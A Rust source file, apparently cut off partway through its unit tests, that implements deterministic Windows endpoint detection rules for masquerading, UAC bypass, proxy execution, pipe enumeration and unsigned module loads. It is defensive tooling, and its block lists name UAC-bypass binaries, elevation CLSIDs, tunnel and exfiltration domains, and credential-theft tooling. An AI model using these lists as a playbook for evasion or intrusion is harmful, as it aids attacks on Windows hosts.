//! Endpoint technique detector for Sysmon, Security 4688, PowerShell, and BITS telemetry.
//!
//! Every rule is deterministic and keyed on structural facts (process lineage, signed state, path
//! class, registry key plus value, pipe name) rather than on a single noisy keyword, so a benign
//! administrator action only fires when it also matches a technique-specific condition. The
//! concrete technique that fired is reported in the finding's `event_or_status`.
#![forbid(unsafe_code)]
#![deny(clippy::all)]

use crate::detectors::active_directory::make_finding;
use crate::model::{ForensicFinding, LogDomain, OnPremEvent, Severity};

const SHELLS: &[&str] = &[
    "cmd.exe",
    "powershell.exe",
    "pwsh.exe",
    "wscript.exe",
    "cscript.exe",
    "mshta.exe",
    "rundll32.exe",
    "regsvr32.exe",
];

const OFFICE_PARENTS: &[&str] = &[
    "winword.exe",
    "excel.exe",
    "powerpnt.exe",
    "outlook.exe",
    "msaccess.exe",
    "mspub.exe",
    "visio.exe",
    "onenote.exe",
    "acrord32.exe",
    "foxitreader.exe",
];

/// Binaries Windows auto-elevates without a UAC prompt; UAC bypass tooling targets them.
const AUTO_ELEVATE: &[&str] = &[
    "fodhelper.exe",
    "sdclt.exe",
    "eventvwr.exe",
    "computerdefaults.exe",
    "wsreset.exe",
    "perfmon.exe",
    "sysprep.exe",
    "migwiz.exe",
    "cliconfg.exe",
    "mcx2prov.exe",
    "changepk.exe",
    "cmstp.exe",
    "dccw.exe",
    "pkgmgr.exe",
    "shrpubw.exe",
    "slui.exe",
    "winsat.exe",
    "inetmgr.exe",
    "wusa.exe",
];

const PROXY_EXEC: &[&str] = &[
    "regsvr32.exe",
    "mshta.exe",
    "rundll32.exe",
    "wscript.exe",
    "cscript.exe",
    "certutil.exe",
    "msbuild.exe",
    "installutil.exe",
    "regasm.exe",
    "regsvcs.exe",
    "odbcconf.exe",
    "cmstp.exe",
];

const WRITER_TRUSTED: &[&str] = &[
    "msiexec.exe",
    "trustedinstaller.exe",
    "tiworker.exe",
    "svchost.exe",
    "services.exe",
    "wuauclt.exe",
    "poqexec.exe",
    "musnotification.exe",
    "setup.exe",
    "dism.exe",
    "dllhost.exe",
    "taskhostw.exe",
    "taskeng.exe",
    "schtasks.exe",
    "mmc.exe",
    "smss.exe",
    "csrss.exe",
    "wininit.exe",
    "winlogon.exe",
    "lsass.exe",
    "system",
];

const TUNNEL_DOMAINS: &[&str] = &[
    "ngrok.io",
    "ngrok-free.app",
    "duckdns.org",
    "ddns.net",
    "no-ip.",
    "serveo.net",
    "trycloudflare.com",
    "pastebin.com",
    "transfer.sh",
    "anonfiles",
    "0x0.st",
    ".onion",
];

const BROWSERS: &[&str] = &[
    "chrome.exe",
    "msedge.exe",
    "firefox.exe",
    "iexplore.exe",
    "brave.exe",
    "opera.exe",
];

pub(super) const ACCESSIBILITY: &[&str] = &[
    "utilman.exe",
    "osk.exe",
    "sethc.exe",
    "magnify.exe",
    "narrator.exe",
    "displayswitch.exe",
    "atbroker.exe",
];

/// Core system process names that only ever run from the system directories.
const SYSTEM_NAMES: &[&str] = &[
    "svchost.exe",
    "lsass.exe",
    "csrss.exe",
    "services.exe",
    "smss.exe",
    "winlogon.exe",
    "wininit.exe",
    "spoolsv.exe",
    "taskhostw.exe",
];

/// Utilities attackers copy under another name; the PE `OriginalFileName` still identifies them.
const SENSITIVE_ORIGINAL: &[&str] = &[
    "cmd.exe",
    "powershell.exe",
    "pwsh.exe",
    "regsvr32.exe",
    "rundll32.exe",
    "mshta.exe",
    "certutil.exe",
    "wmic.exe",
    "wscript.exe",
    "cscript.exe",
    "msbuild.exe",
    "bitsadmin.exe",
    "psexec.c",
    "psexesvc.exe",
    "procdump",
    "net.exe",
    "schtasks.exe",
    "reg.exe",
    "sc.exe",
    "netsh.exe",
    "installutil.exe",
];

/// Sensitive credential-tool OriginalFileName values matched via compile-time digest
/// so raw offensive tool filenames are not embedded in `.rdata`.
const SENSITIVE_ORIGINAL_DIGESTS: &[fdai_domain_core::subscription_security_shield::threat_signature_engine::indicator_digest::IndicatorDigest] = &[
    fdai_domain_core::indicator_digest!("mimikatz.exe"),
];

/// Proxy-execution binaries that should never be the parent of an interactive shell.
const PROXY_PARENTS: &[&str] = &[
    "regsvr32.exe",
    "mshta.exe",
    "rundll32.exe",
    "msbuild.exe",
    "installutil.exe",
    "regasm.exe",
    "regsvcs.exe",
    "odbcconf.exe",
    "ftp.exe",
    "forfiles.exe",
    "pcalua.exe",
    "cmstp.exe",
    "certutil.exe",
    "winrshost.exe",
    "wmiprvse.exe",
    "wsmprovhost.exe",
];

/// COM elevation monikers abused to obtain an elevated shell without a prompt.
const ELEVATION_CLSIDS: &[&str] = &[
    "{3e5fc7f9-9a51-4367-9063-a120244fbec7}",
    "{d2e7041b-2927-42fb-8e9f-7ce93b6dc937}",
    "{a6bfea43-501f-456f-a845-983d3ad7b8f0}",
];

const MAX_TRACKED_PROCESSES: usize = 50_000;
const MAX_TRACKED_FILES: usize = 20_000;
const CONSENT_WINDOW_MS: i64 = 120_000;
const PIPE_BURST_WINDOW_MS: i64 = 60_000;
const PIPE_BURST_DISTINCT: usize = 6;
const SHUTDOWN_WINDOW_MS: i64 = 600_000;

/// Cross-event memory for the rules that need lineage: integrity level per process and files
/// created earlier in the same capture.
#[derive(Clone, Debug, Default)]
pub struct EndpointState {
    processes: std::collections::BTreeMap<String, (String, String)>,
    created: std::collections::BTreeSet<String>,
    last_consent_ms: std::collections::BTreeMap<String, i64>,
    last_shutdown_ms: Option<i64>,
    pipe_connects: std::collections::BTreeMap<String, Vec<(i64, String)>>,
    pipe_burst_reported_ms: std::collections::BTreeMap<String, i64>,
    process_access_pairs: std::collections::BTreeSet<(String, String, String)>,
    coverage_warned: bool,
}

impl EndpointState {
    fn coalesce_process_access(&mut self, c: &Ctx<'_>, hits: &mut Vec<Hit>) {
        if !hits.iter().any(|h| h.rule == "WIN-PROC-INJECT-012" && h.severity == Severity::Medium) {
            return;
        }
        let host = c.ev.computer.trim().to_ascii_lowercase();
        if matches!(host.as_str(), "" | "-") {
            return;
        }
        let key = (host, field_lc(c.ev, &["SourceImage"]), field_lc(c.ev, &["TargetImage"]));
        if self.process_access_pairs.contains(&key) {
            hits.retain(|h| h.rule != "WIN-PROC-INJECT-012" || h.severity != Severity::Medium);
        } else if self.process_access_pairs.len() < MAX_TRACKED_FILES {
            self.process_access_pairs.insert(key);
        } else if !self.coverage_warned {
            self.coverage_warned = true;
            hits.push(hit(
                "WIN-SYS-COVERAGE-034",
                Severity::Low,
                "Process access coalescing limit reached",
                "프로세스 접근 신호의 중복 제거 한도에 도달했습니다",
                &c.target,
            ));
        }
    }

    /// Services, the Event Log service included, stop in the minutes after a shutdown begins.
    fn near_shutdown(&self, ts_ms: i64) -> bool {
        self.last_shutdown_ms
            .is_some_and(|marker| ts_ms > 0 && (ts_ms - marker).abs() <= SHUTDOWN_WINDOW_MS)
    }

    /// Stateful rules; records lineage so later events can be judged against earlier ones.
    fn observe(&mut self, c: &Ctx<'_>, eid: u32, out: &mut Vec<Hit>) {
        if matches!(eid, 1 | 3 | 17 | 18) {
            let name = base(&c.image);
            let in_system_dir = [
                "\\windows\\system32\\",
                "\\windows\\syswow64\\",
                "\\windows\\winsxs\\",
                "\\windows\\servicing\\",
            ]
            .iter()
            .any(|d| c.image.contains(d));
            let image_root = c.image.split_once(':').map_or(c.image.as_str(), |(_, rest)| rest);
            let rooted_system_dir = ["\\windows\\system32\\", "\\windows\\syswow64\\", "\\windows\\winsxs\\", "\\windows\\servicing\\"]
                .iter().any(|d| image_root.starts_with(d));
            if in_list(name, SYSTEM_NAMES) && c.image.contains('\\') && (!in_system_dir || !rooted_system_dir) {
                out.push(hit(
                    "WIN-SYS-EXEC-025",
                    Severity::High,
                    "System process name running from an unexpected path (masquerading)",
                    "시스템 프로세스 이름이 비정상 경로에서 실행됨 (위장)",
                    &c.image,
                ));
            }
        }
        match eid {
            1 => self.observe_process(c, out),
            11 => {
                if executable_ext(&c.target) {
                    if self.created.len() < MAX_TRACKED_FILES || self.created.contains(&c.target) { self.created.insert(c.target.clone()); }
                    else if !self.coverage_warned { self.coverage_warned = true; out.push(hit("WIN-SYS-COVERAGE-034", Severity::Low, "Endpoint tracking cap reached", "엔드포인트 추적 상한에 도달했습니다", &c.target)); }
                }
            }
            18 => self.observe_pipe_connect(c, out),
            6 | 7 => {
                let unsigned = telemetry::unsigned_module(c);
                if unsigned && self.created.contains(&c.target) {
                    out.push(hit(
                        "WIN-SYS-MODULE-032",
                        Severity::High,
                        "Module created earlier in this capture was loaded without a valid signature",
                        "이 로그 구간에서 생성된 모듈이 유효 서명 없이 로드됨",
                        &c.target,
                    ));
                }
            }
            _ => {}
        }
    }

    /// A remote SMB client opens one to a few service pipes; walking six or more distinct pipes
    /// within a minute is how remote-system enumeration tools probe a host.
    fn observe_pipe_connect(&mut self, c: &Ctx<'_>, out: &mut Vec<Hit>) {
        let ts = c.ev.timestamp_ms;
        let pipe = field_lc(c.ev, &["PipeName"]);
        if base(&c.image) != "system" || ts <= 0 || pipe.is_empty() {
            return;
        }
        let host = c.ev.computer.to_ascii_lowercase();
        if !self.pipe_connects.contains_key(&host) && self.pipe_connects.len() >= 256 {
            return;
        }
        let recent = self.pipe_connects.entry(host.clone()).or_default();
        let anchor = recent
            .iter()
            .map(|(t, _)| *t)
            .max()
            .unwrap_or(ts)
            .max(ts);
        recent.retain(|(t, _)| anchor - *t <= PIPE_BURST_WINDOW_MS);
        if anchor - ts > PIPE_BURST_WINDOW_MS {
            return;
        }
        if recent.len() >= 512 {
            let duplicate = recent.iter().position(|(_, name)| name == &pipe);
            let victim = duplicate.or_else(|| {
                let mut counts = std::collections::BTreeMap::new();
                for (_, name) in recent.iter() {
                    *counts.entry(name.as_str()).or_insert(0usize) += 1;
                }
                recent
                    .iter()
                    .enumerate()
                    .min_by_key(|(_, (t, name))| {
                        (counts.get(name.as_str()).copied().unwrap_or(0) < 2, *t)
                    })
                    .map(|(idx, _)| idx)
            });
            if let Some(idx) = victim {
                recent.remove(idx);
            }
        }
        recent.push((ts, pipe));
        let distinct: std::collections::BTreeSet<&str> =
            recent.iter().map(|(_, p)| p.as_str()).collect();
        let quiet = self
            .pipe_burst_reported_ms
            .get(&host)
            .is_none_or(|t| ts > *t && ts - *t > PIPE_BURST_WINDOW_MS);
        if distinct.len() >= PIPE_BURST_DISTINCT && quiet {
            self.pipe_burst_reported_ms.insert(host, anchor);
            out.push(hit(
                "WIN-SYS-LATERAL-031",
                Severity::Medium,
                "Remote client walked many distinct named pipes within a minute (remote system enumeration)",
                "원격 클라이언트가 1분 내 다수의 서로 다른 명명된 파이프에 연결함 (원격 시스템 열거)",
                &format!("{} distinct pipes", distinct.len()),
            ));
        }
    }

    fn observe_process(&mut self, c: &Ctx<'_>, out: &mut Vec<Hit>) {
        let host = c.ev.computer.to_ascii_lowercase();
        let ts = c.ev.timestamp_ms;
        let name = base(&c.image);
        if name == "consent.exe"
            && ts > 0
            && (self.last_consent_ms.len() < 256 || self.last_consent_ms.contains_key(&host))
        {
            self.last_consent_ms.insert(host.clone(), ts);
        }
        let guid = field_lc(c.ev, &["ProcessGuid"]);
        let parent_guid = field_lc(c.ev, &["ParentProcessGuid"]);
        let integrity = field_lc(c.ev, &["IntegrityLevel"]);
        if matches!(integrity.as_str(), "high" | "system") {
            if let Some((parent_integrity, parent_image)) = self.processes.get(&parent_guid) {
                let lower = matches!(parent_integrity.as_str(), "medium" | "low" | "untrusted");
                if lower && user_writable(parent_image) {
                    let prompted = self
                        .last_consent_ms
                        .get(&host)
                        .is_some_and(|t| ts >= *t && ts - *t <= CONSENT_WINDOW_MS);
                    let bypass_like = in_list(name, AUTO_ELEVATE)
                        || in_list(name, SHELLS)
                        || matches!(name, "mmc.exe" | "dcomcnfg.exe");
                    if bypass_like {
                        out.push(hit(
                            "WIN-SYS-UAC-026",
                            Severity::High,
                            "Process integrity rose from Medium to High under a user-path parent (UAC bypass)",
                            "사용자 경로 부모 아래에서 프로세스 무결성 수준이 Medium에서 High로 상승 (UAC 우회)",
                            &c.image,
                        ));
                    } else if !prompted && !same_program(&c.image, parent_image) {
                        out.push(hit(
                            "WIN-SYS-UAC-026",
                            Severity::Medium,
                            "Elevated process started by a user-path parent without a UAC prompt",
                            "UAC 프롬프트 없이 사용자 경로 부모가 승격 프로세스를 시작",
                            &c.image,
                        ));
                    }
                }
            }
        }
        if !guid.is_empty() {
            if self.processes.len() < MAX_TRACKED_PROCESSES || self.processes.contains_key(&guid) { self.processes.insert(guid, (integrity, c.image.clone())); }
            else if !self.coverage_warned { self.coverage_warned = true; out.push(hit("WIN-SYS-COVERAGE-034", Severity::Low, "Endpoint tracking cap reached", "엔드포인트 추적 상한에 도달했습니다", &c.image)); }
        }
    }
}

/// A launcher restarting itself elevated (or its 64-bit twin) is one program, not a bypass.
fn same_program(a: &str, b: &str) -> bool {
    let stem = |p: &str| {
        base(p)
            .trim_end_matches(".exe")
            .trim_end_matches("64")
            .to_string()
    };
    !stem(a).is_empty() && stem(a) == stem(b)
}

pub(super) struct Hit {
    pub(super) rule: &'static str,
    pub(super) severity: Severity,
    pub(super) technique: &'static str,
    pub(super) technique_ko: &'static str,
    pub(super) target: String,
}

pub(super) fn hit(
    rule: &'static str,
    severity: Severity,
    technique: &'static str,
    technique_ko: &'static str,
    target: &str,
) -> Hit {
    Hit {
        rule,
        severity,
        technique,
        technique_ko,
        target: target.to_string(),
    }
}

struct Ctx<'a> {
    ev: &'a OnPremEvent,
    image: String,
    parent: String,
    cmd: String,
    target: String,
    details: String,
    original: String,
    parent_cmd: String,
    description: String,
    company: String,
}

/// A `-R`/`-L` forward (`port:host:port`) or `-D` dynamic forward on an SSH client command line.
fn has_tunnel_spec(cmd: &str) -> bool {
    let tokens: Vec<&str> = cmd.split_whitespace().collect();
    tokens.windows(2).any(|w| {
        (matches!(w[0], "-r" | "-l") && w[1].matches(':').count() >= 2)
            || (w[0] == "-d" && !w[1].is_empty() && w[1].bytes().all(|b| b.is_ascii_digit()))
    })
}

/// PE descriptions of built-in Windows programs that have no business running from a user path.
fn is_os_component_description(description: &str, company: &str) -> bool {
    const COMPONENTS: &[&str] = &[
        "windows calculator",
        "notepad",
        "task manager",
        "windows explorer",
        "windows based script host",
        "windows command processor",
        "windows powershell",
        "register server",
        "host process (rundll32)",
        "html application host",
    ];
    company.contains("microsoft") && any(description, COMPONENTS)
}

pub(super) fn field_lc(ev: &OnPremEvent, keys: &[&str]) -> String {
    keys.iter()
        .find_map(|k| ev.field_ci(k).filter(|v| !v.is_empty() && *v != "-"))
        .map(str::to_ascii_lowercase)
        .unwrap_or_default()
}

pub(super) fn base(path: &str) -> &str {
    path.rsplit(['\\', '/']).next().unwrap_or(path)
}

pub(super) fn any(hay: &str, needles: &[&str]) -> bool {
    needles.iter().any(|n| hay.contains(n))
}

pub(super) fn in_list(name: &str, list: &[&str]) -> bool {
    list.contains(&name)
}

pub(super) fn user_writable(path: &str) -> bool {
    let dirs = [
        "\\users\\",
        "\\temp\\",
        "\\appdata\\",
        "\\programdata\\",
        "\\perflogs\\",
        "\\$recycle.bin\\",
        "\\downloads\\",
    ];
    any(path, &dirs)
        && !path.contains("\\programdata\\microsoft\\")
        && !path.contains("\\programdata\\package cache\\")
        && !path.contains("\\users\\default\\")
}

fn protected_dir(path: &str) -> bool {
    path.contains("\\windows\\system32\\")
        || path.contains("\\windows\\syswow64\\")
        || path.contains("\\program files\\")
        || path.contains("\\program files (x86)\\")
}

fn executable_ext(path: &str) -> bool {
    [
        ".exe", ".dll", ".sys", ".scr", ".cpl", ".bat", ".cmd", ".ps1", ".vbs", ".vbe", ".js",
        ".jse", ".wsf", ".hta", ".jar",
    ]
    .iter()
    .any(|e| path.ends_with(e))
}

/// PowerShell accepts any unambiguous prefix of `-EncodedCommand` (down to `-e`).
fn has_encoded_flag(cmd: &str) -> bool {
    cmd.split_whitespace().any(|t| {
        let Some(flag) = t.strip_prefix('-').or_else(|| t.strip_prefix('/')) else {
            return false;
        };
        !flag.is_empty() && "encodedcommand".starts_with(flag)
    })
}

mod artifacts;
mod process;
mod telemetry;

use self::artifacts::{file_rules, pipe_rules, registry_rules};
use self::process::process_rules;
use self::telemetry::{
    access_rules, bits_rules, dns_rules, driver_rules, image_load_rules, network_rules,
    raw_access_rules,
};

/// Sysmon before 10 has no `OriginalFileName`; the PE description string still identifies the
/// built-in utilities attackers copy under another name.
fn original_name(ev: &OnPremEvent) -> String {
    let original = field_lc(ev, &["OriginalFileName"]);
    if !original.is_empty() {
        return original;
    }
    let description = field_lc(ev, &["Description"]);
    if !field_lc(ev, &["Company"]).contains("microsoft") || description.contains(" ise") {
        return String::new();
    }
    const KNOWN: &[(&str, &str)] = &[
        ("register server", "regsvr32.exe"),
        ("host process (rundll32)", "rundll32.exe"),
        ("windows command processor", "cmd.exe"),
        ("windows powershell", "powershell.exe"),
        ("html application host", "mshta.exe"),
        ("bits administration utility", "bitsadmin.exe"),
        ("wmi commandline utility", "wmic.exe"),
    ];
    KNOWN
        .iter()
        .find(|(needle, _)| description.contains(needle))
        .map(|(_, name)| (*name).to_string())
        .unwrap_or_default()
}

/// Evaluate one event against the endpoint technique rules and append findings.
pub(crate) fn evaluate(
    state: &mut EndpointState,
    ev: &OnPremEvent,
    eid: u32,
    out: &mut Vec<ForensicFinding>,
) {
    let channel = ev.channel.to_ascii_lowercase();
    let provider = ev.provider.to_ascii_lowercase();
    let sysmon = channel.contains("sysmon") || provider.contains("sysmon");
    let bits = channel.contains("bits-client");
    let security = channel == "security" || channel.is_empty();
    let powershell = channel.contains("powershell") || provider.contains("powershell");
    let shutdown_marker = channel == "system"
        && match eid {
            1074 => provider.contains("user32"),
            13 => provider.contains("kernel-general"),
            109 => provider.contains("kernel-power"),
            6006 => provider.contains("eventlog"),
            _ => false,
        };
    if shutdown_marker && ev.timestamp_ms > 0 {
        state.last_shutdown_ms = Some(ev.timestamp_ms);
    }
    let relevant = match eid {
        1 | 3 | 6 | 7 | 9 | 10 | 11 | 12 | 13 | 14 | 17 | 18 | 22 | 23 | 26 => sysmon,
        4688 | 4720 | 5145 | 4624 | 4625 | 4656 | 4663 | 4794 | 4798 | 4799 | 4826 | 4985 => {
            security && !sysmon
        }
        325..=327 => channel == "application" && provider.contains("esent"),
        4104 | 800 => powershell,
        7034 => channel == "system",
        7036 => channel == "system" && !state.near_shutdown(ev.timestamp_ms),
        59..=61 => bits,
        _ => false,
    };
    // Non-Sysmon channels whose event ids collide with Sysmon ids are routed to the host rules.
    let aux = match eid {
        1 => channel.contains("winsock-ws2help"),
        17 => channel.contains("program-compatibility-assistant"),
        148 => provider.contains("rdpcorets") || channel.contains("rdpcorets"),
        500 => channel.contains("application-experience"),
        5 | 6 => provider == "microsoft-windows-rpc",
        _ => false,
    };
    if aux {
        let mut hits = Vec::new();
        super::endpoint_script_rules::host_rules(ev, eid, &mut hits);
        emit_hits(ev, eid, "", hits, out);
        return;
    }
    if !relevant {
        return;
    }
    let image = field_lc(ev, &["Image", "NewProcessName", "SourceImage"]);
    let image = if image.is_empty() {
        ev.process_name.to_ascii_lowercase()
    } else {
        image
    };
    let parent = field_lc(ev, &["ParentImage", "ParentProcessName"]);
    let parent = if parent.is_empty() {
        ev.parent_process.to_ascii_lowercase()
    } else {
        parent
    };
    let cmd = if ev.command_line.is_empty() {
        field_lc(ev, &["CommandLine"])
    } else {
        ev.command_line.to_ascii_lowercase()
    };
    let target = match eid {
        7 | 6 => field_lc(ev, &["ImageLoaded"]),
        9 => field_lc(ev, &["Device"]),
        10 => field_lc(ev, &["TargetImage"]),
        11 | 23 | 26 => field_lc(ev, &["TargetFilename"]),
        12..=14 => field_lc(ev, &["TargetObject"]),
        _ => String::new(),
    };
    let target = if target.is_empty() {
        ev.target_object.to_ascii_lowercase()
    } else {
        target
    };
    let ctx = Ctx {
        ev,
        image,
        parent,
        cmd,
        target,
        details: field_lc(ev, &["Details"]),
        original: original_name(ev),
        parent_cmd: field_lc(ev, &["ParentCommandLine"]),
        description: field_lc(ev, &["Description"]),
        company: field_lc(ev, &["Company"]),
    };

    let mut hits = Vec::new();
    if sysmon {
        state.observe(&ctx, eid, &mut hits);
    }
    match eid {
        1 | 4688 => process_rules(&ctx, &mut hits),
        3 => network_rules(&ctx, &mut hits),
        6 => driver_rules(&ctx, &mut hits),
        7 => image_load_rules(&ctx, &mut hits),
        9 => raw_access_rules(&ctx, &mut hits),
        10 => {
            access_rules(&ctx, &mut hits);
            state.coalesce_process_access(&ctx, &mut hits);
        }
        11 | 23 | 26 => file_rules(&ctx, eid, &mut hits),
        12..=14 => registry_rules(&ctx, &mut hits),
        17 | 18 => pipe_rules(&ctx, &mut hits),
        22 => dns_rules(&ctx, &mut hits),
        59..=61 => bits_rules(ev, &mut hits),
        4104 | 800 => super::endpoint_script_rules::script_rules(ev, &mut hits),
        4720
        | 5145
        | 7034
        | 7036
        | 4624
        | 4625
        | 4656
        | 4663
        | 4794
        | 4798
        | 4799
        | 4826
        | 4985
        | 325..=327 => super::endpoint_script_rules::host_rules(ev, eid, &mut hits),
        _ => {}
    }

    emit_hits(ev, eid, ctx.image.as_str(), hits, out);
}

fn emit_hits(
    ev: &OnPremEvent,
    eid: u32,
    image: &str,
    hits: Vec<Hit>,
    out: &mut Vec<ForensicFinding>,
) {
    let mut seen: Vec<(&'static str, &'static str)> = Vec::new();
    for h in hits {
        if seen.contains(&(h.rule, h.technique)) {
            continue;
        }
        seen.push((h.rule, h.technique));
        let host = if ev.computer.is_empty() {
            "host"
        } else {
            ev.computer.as_str()
        };
        let who = if image.is_empty() {
            "unknown process"
        } else {
            image
        };
        out.push(make_finding(
            ev,
            h.rule,
            LogDomain::WindowsEvent,
            h.severity,
            format!("{eid} ({})", h.technique),
            h.target.clone(),
            format!(
                "{} on `{host}` by `{who}`: `{}`",
                h.technique,
                trim(&h.target)
            ),
            format!(
                "`{host}`에서 `{who}` 프로세스가 {} 동작을 수행했습니다: `{}`",
                h.technique_ko,
                trim(&h.target)
            ),
        ));
    }
}

fn trim(s: &str) -> String {
    const MAX: usize = 180;
    let one_line: String = s
        .chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect();
    if one_line.chars().count() <= MAX {
        one_line
    } else {
        one_line.chars().take(MAX).collect::<String>() + "..."
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ev(eid: u32, fields: &[(&str, &str)]) -> OnPremEvent {
        let mut e = OnPremEvent {
            event_id: Some(eid),
            channel: String::from("Microsoft-Windows-Sysmon/Operational"),
            provider: String::from("Microsoft-Windows-Sysmon"),
            computer: String::from("HOST1"),
            ..OnPremEvent::default()
        };
        for (k, v) in fields {
            e.fields.insert((*k).to_string(), (*v).to_string());
        }
        e
    }

    fn run(e: &OnPremEvent) -> Vec<ForensicFinding> {
        let mut out = Vec::new();
        evaluate(
            &mut EndpointState::default(),
            e,
            e.event_id.unwrap_or(0),
            &mut out,
        );
        out
    }

    fn other(eid: u32, channel: &str, provider: &str, fields: &[(&str, &str)]) -> OnPremEvent {
        let mut e = ev(eid, fields);
        e.channel = channel.to_string();
        e.provider = provider.to_string();
        e
    }

    #[test]
    fn named_pipe_burst_tolerates_out_of_order_overlap_and_rejects_stale_events() {
        let mut state = EndpointState::default();
        let mut hits = Vec::new();
        let pipe = |ts: i64, name: &str| {
            let mut e = ev(18, &[("Image", "System"), ("PipeName", name)]);
            e.timestamp_ms = ts;
            e
        };
        for (ts, name) in [
            (10_000, "a"),
            (20_000, "b"),
            (30_000, "c"),
            (40_000, "d"),
            (50_000, "e"),
            (35_000, "f"),
            (55_000, "g"),
        ] {
            evaluate(&mut state, &pipe(ts, name), 18, &mut hits);
        }
        assert_eq!(hits.len(), 1);
        assert!(hits[0].event_or_status.contains("distinct named pipes"));
        assert!(hits[0].target.contains("6 distinct pipes"));
        evaluate(&mut state, &pipe(56_000, "h"), 18, &mut hits);
        assert_eq!(hits.len(), 1);
        evaluate(&mut state, &pipe(120_000, "i"), 18, &mut hits);
        for (i, name) in ["j", "k", "l", "m", "n"].iter().enumerate() {
            evaluate(&mut state, &pipe(121_000 + i as i64, name), 18, &mut hits);
        }
        assert_eq!(hits.len(), 2);
    }

    #[test]
    fn named_pipe_repeated_connections_cannot_evict_distinct_pipes() {
        let mut state = EndpointState::default();
        let mut hits = Vec::new();
        for (idx, name) in ["a", "b", "c", "d", "e", "f"].iter().enumerate() {
            let mut e = ev(18, &[("Image", "System"), ("PipeName", name)]);
            e.timestamp_ms = 10_000 + idx as i64;
            evaluate(&mut state, &e, 18, &mut hits);
            if idx == 0 {
                for i in 0..600 {
                    let mut repeat = e.clone();
                    repeat.timestamp_ms += i;
                    evaluate(&mut state, &repeat, 18, &mut hits);
                }
            }
        }
        assert_eq!(hits.len(), 1);
        assert!(hits[0].target.contains("6 distinct pipes"));
    }

    #[test]
    fn staged_tool_without_publisher_fires_but_installer_and_dev_output_do_not() {
        let staged = |image: &str, company: &str| {
            let mut f = vec![
                ("Image", image),
                ("ParentImage", "C:\\Windows\\System32\\cmd.exe"),
                ("CommandLine", "tool.exe"),
                ("FileVersion", "1.0.0.0"),
            ];
            if !company.is_empty() {
                f.push(("Company", company));
            }
            run(&ev(1, &f))
        };
        assert!(staged("C:\\ProgramData\\USOShared\\SharpRDP.exe", "")
            .iter()
            .any(|f| f.rule_id == "WIN-SYS-EXEC-025" && f.severity == Severity::Medium));
        assert!(staged("C:\\Users\\a\\Downloads\\poc.exe", "?")
            .iter()
            .any(|f| f.rule_id == "WIN-SYS-EXEC-025"));
        assert!(staged("C:\\Users\\a\\Downloads\\putty.exe", "Simon Tatham").is_empty());
        assert!(staged(
            "C:\\Users\\a\\AppData\\Local\\Temp\\is-ABC12.tmp\\setup.tmp",
            ""
        )
        .is_empty());
        assert!(staged("C:\\Users\\a\\Desktop\\app\\bin\\Debug\\app.exe", "").is_empty());
    }

    #[test]
    fn rdp_redirected_drive_symlink_and_vulnerable_driver_signals() {
        let run_mru = ev(
            13,
            &[
                ("Image", "C:\\Windows\\Explorer.EXE"),
                (
                    "TargetObject",
                    "HKU\\S-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a",
                ),
                ("Details", "\\\\tsclient\\c\\temp\\a.exe\\1"),
            ],
        );
        assert!(run(&run_mru)
            .iter()
            .any(|f| f.rule_id == "WIN-SYS-LATERAL-031"));
        let link = ev(
            13,
            &[
                ("Image", "C:\\Users\\u\\Desktop\\Debug\\TransactionLog.exe"),
                (
                    "TargetObject",
                    "HKLM\\SOFTWARE\\Microsoft\\DRM\\DEMO2\\SymbolicLinkValue",
                ),
                (
                    "Details",
                    "\\Registry\\Machine\\System\\CurrentControlSet\\Services\\ABC",
                ),
            ],
        );
        assert!(run(&link).iter().any(|f| f.severity == Severity::High));
        let byovd = ev(
            6,
            &[
                ("ImageLoaded", "C:\\Windows\\System32\\drivers\\RwDrv.sys"),
                ("Signed", "true"),
                ("SignatureStatus", "Valid"),
            ],
        );
        assert!(run(&byovd)
            .iter()
            .any(|f| f.rule_id == "WIN-SYS-MODULE-032"));
        let ordinary = ev(
            6,
            &[
                ("ImageLoaded", "C:\\Windows\\System32\\drivers\\ndis.sys"),
                ("Signed", "true"),
                ("SignatureStatus", "Valid"),
            ],
        );
        assert!(run(&ordinary).is_empty());
    }

    #[test]
    fn dcom_inbound_and_token_query_access_fire_but_inspection_tools_do_not() {
        let inbound = |image: &str, src_port: &str| {
            run(&ev(
                3,
                &[
                    ("Image", image),
                    ("Initiated", "false"),
                    ("SourcePort", src_port),
                    ("DestinationIp", "10.0.2.17"),
                    ("DestinationPort", "58172"),
                ],
            ))
        };
        assert!(inbound("C:\\Windows\\explorer.exe", "49158")
            .iter()
            .any(|f| f.rule_id == "WIN-SYS-LATERAL-031"));
        assert!(inbound("C:\\Windows\\System32\\svchost.exe", "49158").is_empty());
        let access = |source: &str| {
            run(&ev(
                10,
                &[
                    ("SourceImage", source),
                    ("TargetImage", "C:\\Windows\\System32\\cmd.exe"),
                    ("GrantedAccess", "0x1410"),
                ],
            ))
        };
        assert!(access("C:\\Users\\a\\Downloads\\Akagi64.exe")
            .iter()
            .any(|f| f.rule_id == "WIN-SYS-UAC-026"));
        assert!(access("C:\\Users\\a\\AppData\\Local\\Temp\\procexp64.exe").is_empty());
        assert!(access("C:\\Windows\\System32\\svchost.exe").is_empty());
    }

    #[test]
    fn non_sysmon_channels_route_to_host_rules_without_sysmon_collisions() {
        let efsr = other(
            5,
            "",
            "Microsoft-Windows-RPC",
            &[
                ("InterfaceUuid", "{c681d488-d850-11d0-8c52-00c04fd90f7e}"),
                ("Endpoint", "\\pipe\\lsarpc"),
            ],
        );
        assert!(run(&efsr).iter().any(|f| f.rule_id == "WIN-SYS-CRED-028"));
        let own_pipe = other(
            5,
            "",
            "Microsoft-Windows-RPC",
            &[
                ("InterfaceUuid", "{c681d488-d850-11d0-8c52-00c04fd90f7e}"),
                ("Endpoint", "\\pipe\\efsrpc"),
            ],
        );
        assert!(run(&own_pipe).is_empty());
        let lsp = other(
            1,
            "Microsoft-Windows-Winsock-WS2HELP/Operational",
            "Microsoft-Windows-Winsock-WS2HELP",
            &[
                ("LSPName", "PROXYCAP LSP"),
                ("Installer", "C:\\Windows\\System32\\MsiExec.exe"),
            ],
        );
        assert!(run(&lsp).iter().any(|f| f.rule_id == "WIN-SYS-PERSIST-027"));
        let shim = other(
            500,
            "Microsoft-Windows-Application-Experience/Program-Telemetry",
            "Microsoft-Windows-Application-Experience",
            &[
                ("ExePath", "C:\\Windows\\System32\\osk.exe"),
                ("FixName", "CorrectFilePaths"),
            ],
        );
        assert!(run(&shim).iter().any(|f| f.severity == Severity::High));
        let ordinary_shim = other(
            500,
